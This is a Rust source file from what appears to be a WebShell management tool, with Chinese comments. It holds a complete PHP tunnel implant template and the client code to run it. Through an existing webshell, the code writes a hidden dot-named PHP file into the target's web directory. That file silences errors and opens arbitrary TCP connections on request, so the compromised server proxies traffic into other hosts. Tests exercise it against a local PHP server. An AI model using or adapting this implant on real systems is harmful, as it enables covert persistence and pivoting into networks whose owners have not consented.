//! P5 真实 WebShell 隧道载体（PHP，DualChannel：上行短 POST + 下行流式长拉取）。
//!
//! 设计要点（与 `docs/15` 对应）：
//! - **端点部署**：把自包含 PHP 隧道端点写入目标目录（`.dsw_t_<随机>.php`），
//!   令牌只以 SHA-256 哈希形式嵌入载荷；端点位于 WebShell 同目录，URL 直接从
//!   Shell endpoint 派生。
//! - **帧交换**：客户端出站帧通过 `?op=push` 原样追加到目标临时队列文件；服务端
//!   通过 `?op=pull` 长连接流式输出帧（`X-Accel-Buffering: no` + 逐帧 flush）。
//!   上行与下行分离，适配 PHP-FPM / 内置服务器这类同步短生命周期 SAPI。
//! - **服务端多路复用**：PHP 端解析 `Frame`（24 字节头），按 `OPEN` 帧载荷里的
//!   `host:port` 建立 `stream_socket_client` TCP 连接，在 `stream_select` 循环里把
//!   `DATA` / `WINDOW_UPDATE` / `HALF_CLOSE` / `RESET` 映射到目标 socket 读写，
//!   受每流发送窗口约束；本端 `MuxEngine` 消费返回帧，形成真实数据面。
//! - **能力探测**：`?op=probe_stream` 分两次 flush（间隔 150ms）；客户端按两次
//!   数据到达的时间差判断反代是否强制缓冲，交给 [`super::carrier::select_carrier`]
//!   得出 `DualChannel` / `ShortPoll`。
//!
//! 已知边界：PHP 同步 SAPI 无法在 HTTP 请求结束后保留目标 socket，因此单条 pull
//! 长连接的生命周期（默认/上限 30s）即当前载体窗口；到期后 PHP 端关闭 socket，客户端
//! 需用新流重新建连。真正的跨请求常驻需要 Swoole/Workerman 或目标侧常驻进程。

use std::io::Read;
use std::sync::mpsc;
use std::thread;
use std::time::{Duration, Instant};

use reqwest::blocking::Response;
use serde_json::Value;

use dosword_sdk::domain::AppSettings;
use dosword_sdk::{Protocol, SessionState};

use super::carrier::{CarrierDecision, CarrierMode, CarrierProbe};
use super::frame::{Frame, read_frame};
use super::mux::{MuxConfig, MuxEngine, MuxEvent, Role, SendOutcome};

/// 鉴权头：值 = 部署时生成的随机令牌。
pub const TUNNEL_TOKEN_HEADER: &str = "X-DSW-Tunnel-Token";
/// 单次 `push` 请求体上限（与 PHP 端点保持一致）。
pub const MAX_PUSH_BYTES: usize = 1024 * 1024;
/// `pull` 单次最长流式窗口（毫秒）。
pub const MAX_PULL_WINDOW_MS: u64 = 30_000;
/// 默认 `pull` 流式窗口（毫秒）。
pub const DEFAULT_PULL_WINDOW_MS: u64 = 15_000;

const PHP_TUNNEL_TEMPLATE: &str = r##"<?php
@ini_set('display_errors','0');@error_reporting(0);@set_time_limit(0);
$dsw_tok_hash='__TOKEN_HASH__';
$dsw_tk=isset($_SERVER['HTTP_X_DSW_TUNNEL_TOKEN'])?(string)$_SERVER['HTTP_X_DSW_TUNNEL_TOKEN']:'';
if($dsw_tk==='' || !function_exists('hash_equals') || !hash_equals($dsw_tok_hash, hash('sha256', $dsw_tk))){ http_response_code(403); echo 'AUTH_FAIL'; exit; }
$dsw_op=isset($_GET['op'])?(string)$_GET['op']:'ping';
$dsw_base=rtrim(sys_get_temp_dir(),'/\\').DIRECTORY_SEPARATOR.'dsw_t_'.substr($dsw_tok_hash,0,24);
header('Cache-Control: no-store'); header('X-Accel-Buffering: no');
function dsw_qwrite($path,$data){$fp=@fopen($path,'ab');if(!$fp)return false;if(!@flock($fp,LOCK_EX)){@fclose($fp);return false;}$n=0;$len=strlen($data);while($n<$len){$w=@fwrite($fp,substr($data,$n));if($w===false||$w===0)break;$n+=$w;}@fflush($fp);@flock($fp,LOCK_UN);@fclose($fp);return $n===$len;}
function dsw_qtake($path){$fp=@fopen($path,'c+b');if(!$fp)return '';if(!@flock($fp,LOCK_EX)){@fclose($fp);return '';}@rewind($fp);$data=@stream_get_contents($fp);@ftruncate($fp,0);@fflush($fp);@flock($fp,LOCK_UN);@fclose($fp);return is_string($data)?$data:'';}
function dsw_enc($tid,$type,$sid,$seq,$payload){return chr(1).chr($type).chr(0).chr(0).$tid.pack('NNN',$sid,$seq,strlen($payload)).$payload;}
function dsw_flush_out(&$out){if($out==='')return;echo $out;$out='';@flush();}
if($dsw_op==='ping'){header('Content-Type: application/json');echo json_encode(array('ok'=>true,'php'=>PHP_VERSION,'sapi'=>PHP_SAPI));exit;}
if($dsw_op==='probe_stream'){@ini_set('output_buffering','0');@ini_set('zlib.output_compression','0');while(ob_get_level()>0){@ob_end_flush();}ob_implicit_flush(true);header('Content-Type: application/octet-stream');echo "DSW_PROBE:0\n";@flush();usleep(150000);echo "DSW_PROBE:1\n";@flush();exit;}
if($dsw_op==='push'){header('Content-Type: application/json');if(($_SERVER['REQUEST_METHOD']??'')!=='POST'){echo json_encode(array('ok'=>false,'error'=>'POST required'));exit;}$raw=@file_get_contents('php://input');if($raw===false)$raw='';if(strlen($raw)>1048576){echo json_encode(array('ok'=>false,'error'=>'too large'));exit;}$ok=dsw_qwrite($dsw_base.'.q',$raw);echo json_encode(array('ok'=>$ok,'bytes'=>strlen($raw)));exit;}
if($dsw_op==='stop'){header('Content-Type: application/json');@file_put_contents($dsw_base.'.stop','1');echo json_encode(array('ok'=>true));exit;}
if($dsw_op==='destroy'){header('Content-Type: application/json');@unlink($dsw_base.'.q');@unlink($dsw_base.'.stop');echo json_encode(array('ok'=>true));exit;}
if($dsw_op!=='pull'){http_response_code(400);echo 'BAD_OP';exit;}
@ini_set('output_buffering','0');@ini_set('zlib.output_compression','0');
while(ob_get_level()>0){@ob_end_flush();}
ob_implicit_flush(true);
header('Content-Type: application/octet-stream');
$max_ms=isset($_GET['max_ms'])?(int)$_GET['max_ms']:15000;
if($max_ms<200)$max_ms=200; if($max_ms>30000)$max_ms=30000;
$deadline=microtime(true)+($max_ms/1000.0);
$max_frame=16384; $streams=array(); $inbuf=''; $out=''; $saw_open=false;
@unlink($dsw_base.'.stop');
while(microtime(true)<$deadline){
  if(@file_exists($dsw_base.'.stop')){break;}
  $data=dsw_qtake($dsw_base.'.q');
  if($inbuf!==''){$data=$inbuf.$data;$inbuf='';}
  $off=0;$len=strlen($data);
  while($len-$off>=24){
    if(ord($data[$off])!==1){$off=$len;break;}
    $type=ord($data[$off+1]);
    $tid=substr($data,$off+4,8);
    $h=unpack('Nsid/Nseq/Nplen',substr($data,$off+12,12));
    $plen=$h['plen'];
    if($plen>65536 || $off+24+$plen>$len) break;
    $payload=substr($data,$off+24,$plen);
    $off+=24+$plen;
    $sid=$h['sid'];
    if($type===7){$out.=dsw_enc($tid,7,0,0,'');continue;}
    if($type===1){
      $saw_open=true;
      if(isset($streams[$sid]) || $plen<4){$out.=dsw_enc($tid,6,$sid,0,'');continue;}
      $pw=unpack('N',substr($payload,0,4))[1];
      $target=trim(substr($payload,4));
      if($target==='' || preg_match('/[\s\x00-\x1f]/',$target)){$out.=dsw_enc($tid,6,$sid,0,'');continue;}
      $errno=0;$errstr='';
      $sock=@stream_socket_client('tcp://'.$target,$errno,$errstr,5.0,STREAM_CLIENT_CONNECT);
      if(!$sock){$out.=dsw_enc($tid,6,$sid,0,'');continue;}
      @stream_set_blocking($sock,false);
      $streams[$sid]=array('sock'=>$sock,'tid'=>$tid,'seq'=>0,'send_window'=>$pw,'out'=>'','client_fin'=>false,'target_fin'=>false,'shut'=>false);
      $out.=dsw_enc($tid,2,$sid,0,pack('N',262144));
      continue;
    }
    if(!isset($streams[$sid])) continue;
    if($type===3){$streams[$sid]['out'].=$payload;}
    elseif($type===4){if($plen===4){$delta=unpack('N',$payload)[1];$streams[$sid]['send_window']+=$delta;}}
    elseif($type===5){$streams[$sid]['client_fin']=true;}
    elseif($type===6){@fclose($streams[$sid]['sock']);unset($streams[$sid]);}
  }
  if($off<$len)$inbuf=substr($data,$off);
  foreach($streams as $sid=>$st){
    if(!isset($streams[$sid])) continue;
    if($streams[$sid]['out']!==''){
      $n=@fwrite($streams[$sid]['sock'],$streams[$sid]['out']);
      if($n===false){$out.=dsw_enc($streams[$sid]['tid'],6,$sid,0,'');@fclose($streams[$sid]['sock']);unset($streams[$sid]);continue;}
      if($n>0)$streams[$sid]['out']=substr($streams[$sid]['out'],$n);
    }
    if($streams[$sid]['client_fin'] && $streams[$sid]['out']==='' && !$streams[$sid]['shut']){
      @stream_socket_shutdown($streams[$sid]['sock'],STREAM_SHUT_WR);
      $streams[$sid]['shut']=true;
    }
  }
  $read=array();$write=array();
  foreach($streams as $sid=>$st){
    if(!$st['target_fin'] && $st['send_window']>0)$read[]=$st['sock'];
    if($st['out']!=='')$write[]=$st['sock'];
  }
  if($read || $write){
    $except=null;
    $changed=@stream_select($read,$write,$except,0,20000);
    if($changed!==false && $changed>0){
      foreach($read as $sock){
        foreach($streams as $sid=>$st){
          if($st['sock']!==$sock) continue;
          $want=min($max_frame,$st['send_window']);
          $chunk=@fread($sock,$want);
          if($chunk==='' || $chunk===false){
            if(@feof($sock) && !$streams[$sid]['target_fin']){
              $out.=dsw_enc($streams[$sid]['tid'],5,$sid,$streams[$sid]['seq']++,'');
              $streams[$sid]['target_fin']=true;
            }
          } elseif(strlen($chunk)>0){
            $streams[$sid]['send_window']-=strlen($chunk);
            $out.=dsw_enc($streams[$sid]['tid'],3,$sid,$streams[$sid]['seq']++,$chunk);
          }
          break;
        }
      }
      foreach($write as $sock){
        foreach($streams as $sid=>$st){
          if($st['sock']!==$sock) continue;
          if($streams[$sid]['out']!==''){
            $n=@fwrite($sock,$streams[$sid]['out']);
            if($n===false){$out.=dsw_enc($streams[$sid]['tid'],6,$sid,0,'');@fclose($sock);unset($streams[$sid]);}
            elseif($n>0)$streams[$sid]['out']=substr($streams[$sid]['out'],$n);
          }
          break;
        }
      }
    }
  } else { usleep(15000); }
  foreach($streams as $sid=>$st){
    if($st['target_fin'] && $st['client_fin'] && $st['out']===''){
      @fclose($st['sock']); unset($streams[$sid]);
    }
  }
  dsw_flush_out($out);
  if($saw_open && count($streams)===0){ break; }
}
foreach($streams as $st){ @fclose($st['sock']); }
@flush();
exit;
"##;

/// 生成自包含 PHP 隧道端点载荷（令牌只以 SHA-256 哈希形式出现）。
pub fn build_php_payload(token: &str) -> String {
    let token_hash = crate::policy::sha256_hex(token);
    PHP_TUNNEL_TEMPLATE.replace("__TOKEN_HASH__", &token_hash)
}

/// 从 Shell endpoint 派生同目录端点 URL（去掉原查询串与 fragment）。
pub fn derive_endpoint_url(shell_endpoint: &str, filename: &str) -> Result<String, String> {
    let mut url =
        url::Url::parse(shell_endpoint).map_err(|error| format!("Shell endpoint 非法：{error}"))?;
    let path = url.path().to_string();
    let parent = match path.rfind('/') {
        Some(0) | None => "",
        Some(index) => &path[..index],
    };
    url.set_path(&format!("{parent}/{filename}"));
    url.set_query(None);
    url.set_fragment(None);
    Ok(url.to_string())
}

/// 目标端点上的 HTTP 载体客户端（只依赖 endpoint/token，可跨线程克隆）。
#[derive(Clone)]
pub struct PhpCarrierClient {
    endpoint_url: String,
    token: String,
    client: reqwest::blocking::Client,
}

impl PhpCarrierClient {
    pub fn new(
        endpoint_url: impl Into<String>,
        token: impl Into<String>,
        settings: &AppSettings,
    ) -> Self {
        Self {
            endpoint_url: endpoint_url.into(),
            token: token.into(),
            client: crate::protocol::transport::build_client(settings),
        }
    }

    pub fn endpoint_url(&self) -> &str {
        &self.endpoint_url
    }

    fn op_url(&self, op: &str, extra: &[(&str, String)]) -> String {
        match url::Url::parse(&self.endpoint_url) {
            Ok(mut url) => {
                {
                    let mut pairs = url.query_pairs_mut();
                    pairs.append_pair("op", op);
                    for (key, value) in extra {
                        pairs.append_pair(key, value);
                    }
                }
                url.to_string()
            }
            Err(_) => format!("{}?op={op}", self.endpoint_url),
        }
    }

    fn check_status(response: &Response, op: &str) -> Result<(), String> {
        let status = response.status();
        if status.is_success() {
            return Ok(());
        }
        if status.as_u16() == 403 {
            return Err(format!("隧道载体鉴权失败（{op}: HTTP 403）"));
        }
        Err(format!("隧道载体返回 HTTP {}（{op}）", status.as_u16()))
    }

    fn read_json(response: Response, op: &str) -> Result<Value, String> {
        let status = response.status();
        let text = response
            .text()
            .map_err(|error| format!("读取载体响应失败：{error}"))?;
        if !status.is_success() {
            if status.as_u16() == 403 {
                return Err(format!("隧道载体鉴权失败（{op}: HTTP 403）"));
            }
            return Err(format!(
                "隧道载体返回 HTTP {}（{op}）：{text}",
                status.as_u16()
            ));
        }
        let value: Value = serde_json::from_str(&text)
            .map_err(|error| format!("载体响应不是合法 JSON（{op}）：{error}"))?;
        if value.get("ok") != Some(&Value::Bool(true)) {
            let message = value
                .get("error")
                .and_then(Value::as_str)
                .unwrap_or("ok != true");
            return Err(format!("载体操作失败（{op}）：{message}"));
        }
        Ok(value)
    }

    /// 轻量探活 + 鉴权检查。
    pub fn ping(&self) -> Result<Value, String> {
        let response = self
            .client
            .get(self.op_url("ping", &[]))
            .header(TUNNEL_TOKEN_HEADER, &self.token)
            .timeout(Duration::from_secs(10))
            .send()
            .map_err(|error| format!("隧道载体不可达：{error}"))?;
        Self::read_json(response, "ping")
    }

    /// 探测下行能否边写边 flush：端点间隔 150ms 输出两行标记，按客户端观察到的
    /// 两次到达时间差判断；若一次收到则说明反代缓冲了响应。
    pub fn probe_stream(&self) -> bool {
        let Ok(response) = self
            .client
            .get(self.op_url("probe_stream", &[]))
            .header(TUNNEL_TOKEN_HEADER, &self.token)
            .timeout(Duration::from_secs(10))
            .send()
        else {
            return false;
        };
        if !response.status().is_success() {
            return false;
        }
        let start = Instant::now();
        let mut response = response;
        let mut text = Vec::new();
        let mut buf = [0u8; 64];
        let mut first_seen: Option<Duration> = None;
        let mut second_seen: Option<Duration> = None;
        loop {
            match response.read(&mut buf) {
                Ok(0) => break,
                Ok(count) => {
                    text.extend_from_slice(&buf[..count]);
                    if first_seen.is_none() && contains_bytes(&text, b"DSW_PROBE:0\n") {
                        first_seen = Some(start.elapsed());
                    }
                    if second_seen.is_none() && contains_bytes(&text, b"DSW_PROBE:1\n") {
                        second_seen = Some(start.elapsed());
                    }
                }
                Err(_) => return false,
            }
        }
        match (first_seen, second_seen) {
            (Some(first), Some(second)) => {
                second.saturating_sub(first) >= Duration::from_millis(80)
            }
            _ => false,
        }
    }

    /// 完整能力探测（心跳/空闲上限取保守值），交给 `select_carrier` 决策。
    pub fn probe(&self) -> Result<CarrierProbe, String> {
        let _ = self.ping()?;
        let stream_ok = self.probe_stream();
        Ok(CarrierProbe {
            upgrade_supported: false,
            chunked_response_flush: false,
            request_streaming: false,
            buffering_detected: !stream_ok,
            max_idle_secs: Some(30),
            max_request_bytes: Some(MAX_PUSH_BYTES as u64),
        })
    }

    /// 上行：把一组帧编码为原始字节追加到服务端队列。
    pub fn push_frames(&self, frames: &[Frame]) -> Result<usize, String> {
        if frames.is_empty() {
            return Ok(0);
        }
        let mut body = Vec::new();
        for frame in frames {
            body.extend_from_slice(&frame.encode()?);
        }
        if body.len() > MAX_PUSH_BYTES {
            return Err(format!(
                "单次 push 超过上限（{} > {MAX_PUSH_BYTES}）",
                body.len()
            ));
        }
        let response = self
            .client
            .post(self.op_url("push", &[]))
            .header(TUNNEL_TOKEN_HEADER, &self.token)
            .header("Content-Type", "application/octet-stream")
            .timeout(Duration::from_secs(10))
            .body(body.clone())
            .send()
            .map_err(|error| format!("隧道载体上行失败：{error}"))?;
        let value = Self::read_json(response, "push")?;
        let queued = value.get("bytes").and_then(Value::as_u64).unwrap_or(0);
        if queued as usize != body.len() {
            return Err(format!(
                "隧道载体上行写入不完整（{} / {} 字节）",
                queued,
                body.len()
            ));
        }
        Ok(queued as usize)
    }

    /// 下行：流式读取服务端返回的帧，直到端点关闭 pull、回调返回 false 或超时。
    pub fn pull_stream(
        &self,
        max_ms: u64,
        mut on_frame: impl FnMut(Frame) -> bool,
    ) -> Result<(), String> {
        let max_ms = max_ms.clamp(200, MAX_PULL_WINDOW_MS);
        let response = self
            .client
            .get(self.op_url("pull", &[("max_ms", max_ms.to_string())]))
            .header(TUNNEL_TOKEN_HEADER, &self.token)
            .timeout(Duration::from_millis(max_ms + 10_000))
            .send()
            .map_err(|error| format!("隧道载体下行失败：{error}"))?;
        Self::check_status(&response, "pull")?;
        let mut reader = response;
        loop {
            match read_frame(&mut reader) {
                Ok(Some(frame)) => {
                    if !on_frame(frame) {
                        break;
                    }
                }
                Ok(None) => break,
                Err(error) => {
                    return Err(format!("隧道载体下行帧解析失败：{error}"));
                }
            }
        }
        Ok(())
    }

    /// 通知服务端 pull 循环退出（用于客户端提前结束）。
    pub fn stop_pull(&self) {
        let _ = self
            .client
            .get(self.op_url("stop", &[]))
            .header(TUNNEL_TOKEN_HEADER, &self.token)
            .timeout(Duration::from_secs(2))
            .send();
    }

    /// 清理服务端临时队列状态（关闭隧道时调用）。
    pub fn destroy(&self) {
        let _ = self
            .client
            .get(self.op_url("destroy", &[]))
            .header(TUNNEL_TOKEN_HEADER, &self.token)
            .timeout(Duration::from_secs(2))
            .send();
    }

    /// 在已建立的载体上完成一次请求-响应交换：
    /// `OPEN(host:port)` → `OPEN_OK` → 发送 `input` + `HALF_CLOSE` → 读取目标响应直到
    /// 目标 `HALF_CLOSE` / 连接关闭。返回目标写回的全部字节。
    ///
    /// 这一路径把真实 `MuxEngine`（客户端）接到 PHP 端多路复用器上，可作为后续
    /// 本地 SOCKS5 入口的单流转发内核。
    pub fn transact(&self, target: &str, input: &[u8], max_ms: u64) -> Result<Vec<u8>, String> {
        let max_ms = max_ms.clamp(300, MAX_PULL_WINDOW_MS);
        let mut engine = MuxEngine::new(
            super::wire_id(&self.token),
            Role::Client,
            MuxConfig::default(),
        );
        let stream_id = engine
            .open_stream_to(target)
            .map_err(|error| error.to_string())?;
        self.push_frames(&engine.take_outbound())?;

        let (tx, rx) = mpsc::channel::<Result<Frame, String>>();
        let pull_client = self.clone();
        let mut output = Vec::new();
        let mut offset = 0usize;
        let mut fin_sent = false;
        let mut failed: Option<String> = None;
        let started = Instant::now();
        let hard_deadline = Duration::from_millis(max_ms + 3_000);

        thread::scope(|scope| {
            scope.spawn(move || {
                let result = pull_client.pull_stream(max_ms, |frame| tx.send(Ok(frame)).is_ok());
                if let Err(error) = result {
                    let _ = tx.send(Err(error));
                }
            });
            loop {
                let elapsed = started.elapsed();
                if elapsed >= hard_deadline {
                    failed = Some("隧道转发超时".to_string());
                    break;
                }
                let wait = (hard_deadline - elapsed).min(Duration::from_millis(150));
                let incoming = match rx.recv_timeout(wait) {
                    Ok(item) => item,
                    Err(mpsc::RecvTimeoutError::Timeout) => continue,
                    Err(mpsc::RecvTimeoutError::Disconnected) => {
                        if failed.is_none() {
                            failed = Some("隧道载体下行提前结束".to_string());
                        }
                        break;
                    }
                };
                match incoming {
                    Err(error) => {
                        failed = Some(error);
                        break;
                    }
                    Ok(frame) => {
                        let events = match engine.ingest(frame) {
                            Ok(events) => events,
                            Err(error) => {
                                failed = Some(error.to_string());
                                break;
                            }
                        };
                        let mut remote_fin = false;
                        for event in events {
                            match event {
                                MuxEvent::Data { bytes, .. } => output.extend_from_slice(&bytes),
                                MuxEvent::RemoteFin { .. } => remote_fin = true,
                                MuxEvent::Reset { .. } => {
                                    failed = Some("目标连接被重置或拒绝".to_string());
                                }
                                _ => {}
                            }
                        }
                        if failed.is_some() {
                            break;
                        }
                        if !fin_sent {
                            while offset < input.len() {
                                match engine.send_data(stream_id, &input[offset..]) {
                                    Ok(SendOutcome::Sent(0)) | Ok(SendOutcome::Blocked) => break,
                                    Ok(SendOutcome::Sent(count)) => offset += count,
                                    Err(error) => {
                                        failed = Some(error.to_string());
                                        break;
                                    }
                                }
                            }
                            if failed.is_some() {
                                break;
                            }
                            if offset >= input.len() {
                                if let Err(error) = engine.close_stream(stream_id) {
                                    failed = Some(error.to_string());
                                    break;
                                }
                                fin_sent = true;
                            }
                        }
                        let outbound = engine.take_outbound();
                        if !outbound.is_empty()
                            && let Err(error) = self.push_frames(&outbound)
                        {
                            failed = Some(error);
                            break;
                        }
                        if remote_fin {
                            break;
                        }
                    }
                }
            }
            self.stop_pull();
        });

        if let Some(error) = failed {
            return Err(error);
        }
        Ok(output)
    }
}

fn contains_bytes(haystack: &[u8], needle: &[u8]) -> bool {
    !needle.is_empty()
        && haystack
            .windows(needle.len())
            .any(|window| window == needle)
}

/// 已部署的 PHP 隧道载体（绑定到某条 `TunnelSession`）。
pub struct DeployedCarrier {
    pub client: PhpCarrierClient,
    pub remote_path: String,
    pub endpoint_url: String,
    pub token: String,
    pub session_id: Option<String>,
    pub probe: CarrierProbe,
    pub decision: CarrierDecision,
}

/// 把 PHP 隧道端点上传到目标目录并完成连通性与载体能力探测。
///
/// `shell_endpoint` 用于派生同目录端点 URL；`remote_dir` 优先于 `current_dir`。
/// 探测失败会尽力删除已上传文件，避免在目标留下无用脚本。
pub fn deploy_php_carrier(
    protocol: &dyn Protocol,
    session: &dyn SessionState,
    settings: &AppSettings,
    shell_endpoint: &str,
    remote_dir: Option<&str>,
    current_dir: Option<&str>,
    session_id: Option<&str>,
) -> Result<DeployedCarrier, String> {
    let token = format!(
        "{}{}",
        uuid::Uuid::new_v4().simple(),
        uuid::Uuid::new_v4().simple()
    );
    let payload = build_php_payload(&token);
    let filename = format!(".dsw_t_{}.php", &token[..12]);
    let dir = remote_dir
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .or_else(|| current_dir.map(str::trim).filter(|value| !value.is_empty()))
        .ok_or_else(|| "无法确定远端载体部署目录：请显式提供 remoteDir".to_string())?;
    let clean_dir = if dir == "/" {
        String::new()
    } else {
        dir.trim_end_matches(['/', '\\']).to_string()
    };
    let remote_path = format!("{clean_dir}/{filename}");
    let endpoint_url = derive_endpoint_url(shell_endpoint, &filename)?;
    protocol
        .write_file(session, &remote_path, payload.as_bytes(), settings)
        .map_err(|error| format!("上传隧道载体失败（{remote_path}）：{error}"))?;

    let client = PhpCarrierClient::new(endpoint_url.clone(), token.clone(), settings);
    if let Err(error) = client.ping() {
        let _ = protocol.delete_path(session, &remote_path, settings);
        return Err(format!("隧道载体上传成功但探测失败：{error}"));
    }
    let probe = match client.probe() {
        Ok(probe) => probe,
        Err(error) => {
            let _ = protocol.delete_path(session, &remote_path, settings);
            client.destroy();
            return Err(format!("隧道载体能力探测失败：{error}"));
        }
    };
    let decision = super::carrier::select_carrier(&probe);
    if decision.mode == CarrierMode::ShortPoll {
        let _ = protocol.delete_path(session, &remote_path, settings);
        client.destroy();
        return Err(
            "目标链路缓冲了流式响应，无法建立 PHP DualChannel 隧道载体（请关闭反代缓冲或改用其它载体）"
                .to_string(),
        );
    }
    Ok(DeployedCarrier {
        client,
        remote_path,
        endpoint_url,
        token,
        session_id: session_id.map(str::to_string),
        probe,
        decision,
    })
}

/// 清理已部署载体的远端端点文件（best-effort，短超时）。
pub(crate) fn cleanup_remote_payload(state: &crate::AppState, carrier: &DeployedCarrier) {
    let Some(session_id) = carrier.session_id.as_deref() else {
        return;
    };
    let Ok(ctx) = crate::commands::session_ctx(state, session_id) else {
        return;
    };
    let session = {
        let Ok(mut sessions) = state.sessions.lock() else {
            return;
        };
        sessions
            .get_mut(session_id)
            .ok()
            .map(|session| session.state.clone())
    };
    let Some(session) = session else {
        return;
    };
    let mut settings = ctx.settings.clone();
    settings.default_timeout_secs = settings.default_timeout_secs.clamp(1, 2);
    let _ = ctx
        .protocol
        .delete_path(session.as_ref(), &carrier.remote_path, &settings);
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::net::{TcpListener, TcpStream};
    use std::path::PathBuf;
    use std::process::{Child, Command, Stdio};

    fn php_available() -> bool {
        Command::new("php")
            .arg("-v")
            .output()
            .map(|output| output.status.success())
            .unwrap_or(false)
    }

    fn free_port() -> u16 {
        let listener = TcpListener::bind("127.0.0.1:0").expect("绑定临时端口");
        listener.local_addr().unwrap().port()
    }

    struct PhpServer {
        child: Child,
        port: u16,
        dir: PathBuf,
    }

    impl PhpServer {
        fn start(dir: PathBuf) -> Self {
            let port = free_port();
            let mut command = Command::new("php");
            command
                .arg("-S")
                .arg(format!("127.0.0.1:{port}"))
                .arg("-t")
                .arg(&dir)
                .stdout(Stdio::null())
                .stderr(Stdio::null());
            if !cfg!(windows) {
                command.env("PHP_CLI_SERVER_WORKERS", "4");
            }
            let child = command.spawn().expect("启动 PHP 内置服务器");
            let server = Self { child, port, dir };
            for _ in 0..80 {
                if TcpStream::connect(("127.0.0.1", server.port)).is_ok() {
                    return server;
                }
                std::thread::sleep(Duration::from_millis(50));
            }
            panic!("PHP 内置服务器未在预期时间内就绪");
        }
    }

    impl Drop for PhpServer {
        fn drop(&mut self) {
            let _ = self.child.kill();
            let _ = self.child.wait();
            let _ = std::fs::remove_dir_all(&self.dir);
        }
    }

    struct EchoTarget {
        port: u16,
        handle: Option<thread::JoinHandle<()>>,
    }

    impl EchoTarget {
        fn start(response_prefix: &'static [u8]) -> Self {
            let listener = TcpListener::bind("127.0.0.1:0").expect("绑定目标端口");
            let port = listener.local_addr().unwrap().port();
            let handle = thread::spawn(move || {
                if let Ok((mut stream, _)) = listener.accept() {
                    let mut input = Vec::new();
                    let _ = stream.read_to_end(&mut input);
                    let mut reply = response_prefix.to_vec();
                    reply.extend_from_slice(&input);
                    use std::io::Write;
                    let _ = stream.write_all(&reply);
                    let _ = stream.shutdown(std::net::Shutdown::Both);
                }
            });
            Self {
                port,
                handle: Some(handle),
            }
        }

        fn addr(&self) -> String {
            format!("127.0.0.1:{}", self.port)
        }
    }

    impl Drop for EchoTarget {
        fn drop(&mut self) {
            if let Some(handle) = self.handle.take() {
                let _ = TcpStream::connect(("127.0.0.1", self.port));
                let _ = handle.join();
            }
        }
    }

    /// 测试用最小协议：仅实现 write_file / delete_path 到本地目录。
    struct FileOnlyProtocol;

    impl Protocol for FileOnlyProtocol {
        fn id(&self) -> &'static str {
            "test.file_only"
        }
        fn display_name(&self) -> &'static str {
            "FileOnly"
        }
        fn requires_network(&self) -> bool {
            false
        }
        fn probe(
            &self,
            _profile: &dosword_sdk::domain::ShellProfile,
            _settings: &AppSettings,
        ) -> Result<dosword_sdk::domain::ProbeResult, dosword_sdk::ProtocolError> {
            Err(dosword_sdk::ProtocolError::NotSupported("probe".into()))
        }
        fn connect(
            &self,
            _profile: &dosword_sdk::domain::ShellProfile,
            _settings: &AppSettings,
        ) -> Result<
            (Box<dyn SessionState>, dosword_sdk::domain::ProbeResult),
            dosword_sdk::ProtocolError,
        > {
            Err(dosword_sdk::ProtocolError::NotSupported("connect".into()))
        }
        fn execute_command(
            &self,
            _session: &dyn SessionState,
            _command: &str,
            _settings: &AppSettings,
        ) -> Result<dosword_sdk::domain::CommandOutput, dosword_sdk::ProtocolError> {
            Err(dosword_sdk::ProtocolError::NotSupported("exec".into()))
        }
        fn list_dir(
            &self,
            _session: &dyn SessionState,
            _path: &str,
            _settings: &AppSettings,
        ) -> Result<dosword_sdk::domain::DirListing, dosword_sdk::ProtocolError> {
            Err(dosword_sdk::ProtocolError::NotSupported("list".into()))
        }
        fn read_file(
            &self,
            _session: &dyn SessionState,
            _path: &str,
            _settings: &AppSettings,
        ) -> Result<Vec<u8>, dosword_sdk::ProtocolError> {
            Err(dosword_sdk::ProtocolError::NotSupported("read".into()))
        }
        fn write_file(
            &self,
            _session: &dyn SessionState,
            path: &str,
            content: &[u8],
            _settings: &AppSettings,
        ) -> Result<(), dosword_sdk::ProtocolError> {
            std::fs::write(path, content)
                .map_err(|error| dosword_sdk::ProtocolError::ServerError(error.to_string()))
        }
        fn delete_path(
            &self,
            _session: &dyn SessionState,
            path: &str,
            _settings: &AppSettings,
        ) -> Result<(), dosword_sdk::ProtocolError> {
            std::fs::remove_file(path)
                .map_err(|error| dosword_sdk::ProtocolError::ServerError(error.to_string()))
        }
        fn rename_path(
            &self,
            _session: &dyn SessionState,
            _from: &str,
            _to: &str,
            _settings: &AppSettings,
        ) -> Result<(), dosword_sdk::ProtocolError> {
            Err(dosword_sdk::ProtocolError::NotSupported("rename".into()))
        }
    }

    struct DummySession;
    impl SessionState for DummySession {
        fn as_any(&self) -> &dyn std::any::Any {
            self
        }
    }

    #[test]
    fn payload_hides_token_and_endpoint_url_derives_sibling_path() {
        let payload = build_php_payload("super-secret-token");
        assert!(payload.starts_with("<?php"));
        assert!(!payload.contains("super-secret-token"));
        assert!(payload.contains("hash('sha256'"));
        assert!(payload.contains("stream_socket_client"));
        let url = derive_endpoint_url(
            "https://target.example/app/shell.php?x=1#frag",
            ".dsw_t_abc.php",
        )
        .unwrap();
        assert_eq!(url, "https://target.example/app/.dsw_t_abc.php");
        let root =
            derive_endpoint_url("http://127.0.0.1:8080/shell.php", ".dsw_t_abc.php").unwrap();
        assert_eq!(root, "http://127.0.0.1:8080/.dsw_t_abc.php");
    }

    #[test]
    fn deploy_and_dual_channel_round_trip_against_real_php() {
        if !php_available() {
            eprintln!("跳过：php 不可用");
            return;
        }
        let dir =
            std::env::temp_dir().join(format!("dsw-tunnel-{}", uuid::Uuid::new_v4().simple()));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let server = PhpServer::start(dir.clone());
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", server.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("部署 PHP 隧道载体");
        assert_eq!(deployed.decision.mode, CarrierMode::DualChannel);
        assert!(
            deployed
                .endpoint_url
                .starts_with(&format!("http://127.0.0.1:{}/web/", server.port))
        );
        assert!(std::path::Path::new(&deployed.remote_path).exists());

        let target = EchoTarget::start(b"ECHO:");
        let reply = deployed
            .client
            .transact(&target.addr(), b"hello via real webshell carrier", 5000)
            .expect("经 PHP 载体完成往返");
        assert_eq!(reply, b"ECHO:hello via real webshell carrier");
